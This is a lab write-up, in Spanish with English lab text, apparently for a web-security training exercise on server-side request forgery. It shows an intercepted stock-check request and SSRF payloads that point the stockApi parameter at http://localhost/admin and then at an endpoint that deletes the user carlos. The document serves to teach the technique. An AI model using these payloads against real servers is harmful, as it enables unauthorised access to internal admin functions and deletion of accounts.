## Lab: 
Lab: Basic SSRF against the local server

# Objetivo y vulnerabilidad:
This lab has a stock check feature which fetches data from an internal system.
To solve the lab, change the stock check URL to access the admin interface at http://localhost/admin and delete the user carlos.

# Herramientas:
-Burpsuite
-Navegador
-Intercept
-repeater

## Paso a paso y Resultado
- Primero que nada ingresamos al laboratorio y seleccionamos un producto, luego check stock, y lo interceptamos con burpsuite.
- Enviamos esa solicitud al repeater, y nos encontramos con el StockApi, lo cal contiene la dirección en donde se realiza la consulta de Stock.
-Esta línea la podemos cambiar para que apunte a la pista que nos da el ejercicio:

POST /product/stock HTTP/2
Host: 0ae600eb04729a6282cdbaef000e00fa.web-security-academy.net
Cookie: session=LPq1zMDLz1xTv3ScJnnDcQ2WXxzk4fhV
Content-Length: 31
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: es-419,es;q=0.9
Sec-Ch-Ua: "Chromium";v="151", "Not=A?Brand";v="99"
Content-Type: application/x-www-form-urlencoded
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36
Accept: */*
Origin: https://0ae600eb04729a6282cdbaef000e00fa.web-security-academy.net
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://0ae600eb04729a6282cdbaef000e00fa.web-security-academy.net/product?productId=2
Accept-Encoding: gzip, deflate, br
Priority: u=1, i

stockApi=http://localhost/admin      -------------------------------

Gracias a esto el servidor realiza la petición a localhost, es decir, a sí mismo.
Luego reemplazamos stockApi por http://localhost/admin/delete?username=carlos que es lo que nos devolvió más arriba según evidencia.

Y finalmente por:
stockApi=http://localhost/admin/delete?username=carlos